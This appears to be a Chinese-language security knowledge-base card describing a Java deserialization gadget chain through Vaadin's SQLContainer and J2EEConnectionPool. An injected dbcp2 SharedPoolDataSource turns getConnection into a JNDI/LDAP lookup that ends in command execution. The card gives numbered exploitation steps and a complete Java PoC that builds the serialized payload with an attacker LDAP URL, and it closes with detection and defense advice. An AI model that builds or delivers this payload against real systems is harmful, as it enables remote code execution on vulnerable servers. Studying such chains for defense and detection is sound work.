---
id: web-java-deser-vaadin-connectionpool-injected-datasource-getconnection
title: Vaadin J2EEConnectionPool 注入 DataSource 对象：reserveConnection 委托 getConnection，用 dbcp SharedPoolDataSource 的 dataSourceName 触发 JNDI/TomcatEL
type: scenario
domain: web
path: web/java/deserialization
technique: vaadin-j2eeconnectionpool-injected-datasource-getconnection
tags:
- java
- deserialization
- vaadin
- sqlcontainer
- jndi
- dbcp
- datasource
- gadget-chain
- connectionpool
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1067
  verified_at: '2026-12-11T15:09:53+08:00'
  notes: 已对照原文全文及12张图核对：J2EEConnectionPool 两个构造器与 reserveConnection/getDataSource/lookupDataSource 分支（图09/11）、dataSource非空时直接 getDataSource().getConnection()（图11红框）、原文 PoC 用 SharedPoolDataSource.setDataSourceName(ldap://...) 注入 DataSource 对象均一致；NativeSelect->PropertysetItem->BAVEE 触发前缀与原文代码一致。与 web-java-deser-vaadin-sqlcontainer-tablequery-connectionpool-jndi 相比为 dataSource!=null 的另一分支（sink 由注入 DataSource 实现决定，依赖 dbcp2），dedup_review成立，保留。Tabby 缺陷部分为工具评述未单列卡，正确。
url: /docs/web/java/deserialization/web-java-deser-vaadin-connectionpool-injected-datasource-getconnection/
draft: false
kb_aliases:
- J2EEConnectionPool getConnection
- SharedPoolDataSource dataSourceName
- dbcp2 JNDI 反序列化
- Vaadin JDBC attack
- reserveConnection DataSource 注入
- 接口实现替换 gadget
---

## 一句话结论

Vaadin SQLContainer 反序列化链走到 `TableQuery.beginTransaction → connectionPool.reserveConnection` 后，`J2EEConnectionPool` 除了在 `dataSource == null` 时用 `dataSourceJndiName` 做 `InitialContext.lookup`（经典 JNDI 变体）之外，还可以用「接受 `DataSource` 对象」的构造函数把 `dataSource` 字段直接注入为攻击者选择的连接池实现：`reserveConnection()` 会执行 `getDataSource().getConnection()`，若注入 Tomcat dbcp2 的 `SharedPoolDataSource` 并把 `dataSourceName` 设为 `ldap://attacker/...`，其 `getConnection()` 内部对该名字做 JNDI 查找，链最终以 JNDI 注入（配 TomcatEL 等本地 gadget）收尾；换成其它 DataSource 实现也可把链尾变成任意 JDBC 连接发起。

## 原理

- **J2EEConnectionPool 的两个分支**：该类字段为 `dataSourceJndiName` 与 `dataSource`（默认 null），并提供两个构造器——`J2EEConnectionPool(String dataSourceJndiName)` 与 `J2EEConnectionPool(DataSource dataSource)`。`reserveConnection()` 的实现是：
  ```java
  public Connection reserveConnection() throws SQLException {
      Connection conn = getDataSource().getConnection();
      conn.setAutoCommit(false);
      return conn;
  }
  private DataSource getDataSource() throws SQLException {
      if (dataSource == null) { dataSource = lookupDataSource(); }
      return dataSource;
  }
  ```
  即 `dataSource` 非空时，直接调用注入 DataSource 的 `getConnection()`；只有为空时才 `InitialContext.lookup(dataSourceJndiName)`。
- **为什么注入 DataSource 危险**：`getConnection()` 是 DataSource 接口方法，具体行为完全由实现类决定。攻击者在序列化前把 `dataSource` 字段设为任意 `Serializable` 的 DataSource 实现即可控制链尾：
  - `org.apache.tomcat.dbcp.dbcp2.datasources.SharedPoolDataSource`：`setDataSourceName("ldap://attacker:1389/TomcatEL/Command/calc")` 后，`getConnection()` 会按该名字做 JNDI 查找，命中攻击者 LDAP 服务返回的引用/序列化对象，可在本地 classpath 有 Tomcat EL/BeanFactory 等 gadget 时执行命令（原文 PoC 即此写法）；
  - 其它 DataSource（伪 MySQL `DriverManagerDataSource`、H2 `init` 等）则把链尾变成可控 JDBC URL，续接既有 JDBC attack 面。
- **链的前半段不变**：`BadAttributeValueExpException.readObject → val.toString()`（val=PropertysetItem）→ `PropertysetItem.toString` 遍历属性调用 `Property.getValue()` → `AbstractSelect`（原文 PoC 用 `NativeSelect`）的 `getValue()` 执行 `items.containsId(value)` → `items=SQLContainer`、`value=RowId` → `SQLContainer.containsId → queryDelegate.containsRowWithKey` → `queryDelegate=TableQuery` → 非事务状态下 `beginTransaction()` → `connectionPool.reserveConnection()`。
- **与经典 JNDI 变体的区别**：经典链把 `J2EEConnectionPool` 用字符串构造器初始化（`dataSourceJndiName`），链尾固定为 `lookupDataSource()`；本变体把 `connectionPool` 构造为「携带注入 DataSource」的实例，链尾由该 DataSource 实现决定——同一个 `reserveConnection` 方法内走了另一条分支，PoC 与依赖（需 dbcp2 等 DateSource 实现）也不同。
- **为什么这条链不易被静态工具发现**：本变体的关键调用是连续调用 `getDataSource().getConnection()`，污点/调用图工具若只建模直接调用、不处理链式调用的返回值传播，会漏掉 `DataSource#getConnection` 这一 sink；原文即借此总结了 Tabby 的该类检测缺陷，需要人工补全接口实现关系（`JDBCConnectionPool.reserveConnection` 的 ALIAS）才能在图里接通。

## 触发条件

- 存在 Java 原生反序列化入口，`BadAttributeValueExpException` 或其它 toString 触发器可用。
- classpath 含 Vaadin 7.x 及其 sqlcontainer 组件（`PropertysetItem`、`NativeSelect`/`AbstractSelect`、`SQLContainer`、`TableQuery`、`RowId`、`DefaultSQLGenerator`、`J2EEConnectionPool`）。
- 目标 classpath 另有可序列化的 DataSource 实现（如 Tomcat dbcp2 `SharedPoolDataSource`），且目标可出网访问攻击者的 LDAP/RMI 或伪数据库服务。
- 过滤器未拦截上述类组合（只拦 `NestedMethodProperty`/`TemplatesImpl` 的名单拦不住本链）。

## 利用步骤

1. 准备 DataSource sink：`SharedPoolDataSource ds = new SharedPoolDataSource(); ds.setDataSourceName("ldap://attacker:1389/TomcatEL/Command/calc");`（或选择伪 MySQL/H2 等其它实现）。
2. `J2EEConnectionPool pool = new J2EEConnectionPool(ds);` 让 `dataSource` 字段非空。
3. 无构造器实例化 `TableQuery`，反射填 `primaryKeyColumns`（空 ArrayList）、`sqlGenerator`（`new DefaultSQLGenerator()`）、`connectionPool`（上一步的 pool）；无参构造 `SQLContainer` 并反射把 `queryDelegate` 指向该 TableQuery。
4. `NativeSelect`（或 ListSelect）反射设置 `value=new RowId(...)`、`multiSelect=true`、`items=sqlContainer`。
5. `PropertysetItem.addItemProperty("test", nativeSelect)`；把 item 反射写入 `BadAttributeValueExpException.val`。
6. 序列化投递；反序列化触发 `reserveConnection → getDataSource().getConnection()`，由 SharedPoolDataSource 对 dataSourceName 做 JNDI 查找，LDAP 服务返回恶意引用/序列化对象完成命令执行。

## PoC

```java
String command = "ldap://127.0.0.1:1389/TomcatEL/Command/calc";
SharedPoolDataSource dataSource = new SharedPoolDataSource();   // Tomcat dbcp2
dataSource.setDataSourceName(command);
J2EEConnectionPool pool = new J2EEConnectionPool(dataSource);   // dataSource 字段非空

TableQuery tableQuery = (TableQuery) ReflectionUtil.createWithoutConstructor(TableQuery.class);
ReflectionUtil.setFieldValue(tableQuery, "primaryKeyColumns", new ArrayList<>());
ReflectionUtil.setFieldValue(tableQuery, "sqlGenerator", new DefaultSQLGenerator());
ReflectionUtil.setFieldValue(tableQuery, "connectionPool", pool);

SQLContainer sqlContainer = SQLContainer.class.getDeclaredConstructor().newInstance();
ReflectionUtil.setFieldValue(sqlContainer, "queryDelegate", tableQuery);

NativeSelect nativeSelect = new NativeSelect();
ReflectionUtil.setFieldValue(nativeSelect, "value", new RowId());
ReflectionUtil.setFieldValue(nativeSelect, "items", sqlContainer);
ReflectionUtil.setFieldValue(nativeSelect, "multiSelect", true);

PropertysetItem item = new PropertysetItem();
item.addItemProperty("test", nativeSelect);

BadAttributeValueExpException ex = new BadAttributeValueExpException("test");
ReflectionUtil.setFieldValue(ex, "val", item);
// Serializer.serialize(ex) 并投递
```

说明：原文依赖 dbcp2（`org.apache.tomcat.dbcp.dbcp2.datasources.SharedPoolDataSource`）与 Tomcat EL/BeanFactory 类；`dataSourceName` 也可换成其它 DataSource 实现对应参数，改走 JDBC URL 攻击面。

## 变体与关联

- **同方法另一分支**：`dataSource == null` 时 `lookupDataSource()` 用 `dataSourceJndiName` 做 `InitialContext.lookup`，见 [[web-java-deser-vaadin-sqlcontainer-tablequery-connectionpool-jndi]]；本卡是 `dataSource` 非空分支，sink 由注入的 DataSource 实现决定。
- **同链 JDBC URL 变体**：`connectionPool` 换成 `SimpleJDBCConnectionPool` 后走 `DriverManager.getConnection(connectionUri, ...)`，见 [[web-java-deser-vaadin-sqlcontainer-simplejdbcpool-getconnection-jdbc-url]]。
- **DataSource 作为 sink 的通用玩法**：伪 MySQL `MysqlDataSource`（LOCAL INFILE 读文件/autoDeserialize）、mchange/c3p0 `DriverManagerDataSource`（H2 INIT）、`PGSimpleDataSource`（socketFactory 拉取 Spring XML）等，见 [[web-java-deser-getter-bridge-jdbc-datasource-getconnection-sink]]。
- **接口实现替换思路**：`J2EEConnectionPool.reserveConnection` 通过接口方法委托到字段中的实现对象，任何可序列化的实现都可替换 sink；同类「接口/实现 ALIAS」也是静态分析工具容易漏建模的位置。
- **边界**：Vaadin/sqlcontainer 版本影响字段名；高版本 JDK 的 JNDI trustURLCodebase 限制需本地 gadget；目标 classpath 无合适 DataSource 实现时本变体不可用（此时回退经典 lookup 变体）。

## 检测与防御

- 检测：反序列化流中出现 `J2EEConnectionPool` + `SharedPoolDataSource`/其它 DataSource + `SQLContainer`/`TableQuery` 组合；`readObject` 栈上出现 `DataSource.getConnection` 或 `InitialContext.lookup`；进程对 LDAP/RMI/数据库端口的异常外连。
- 防御：反序列化类白名单拒绝 Vaadin UI/sqlcontainer 对象图；移除不必要的 vaadin-sqlcontainer 与 dbcp 依赖；限制出站 LDAP/RMI；升级 JDK 保持 `trustURLCodebase=false` 并管控本地 JNDI 工厂；审计静态分析调用图时将接口实现替换与链式调用返回值纳入 sink 建模。
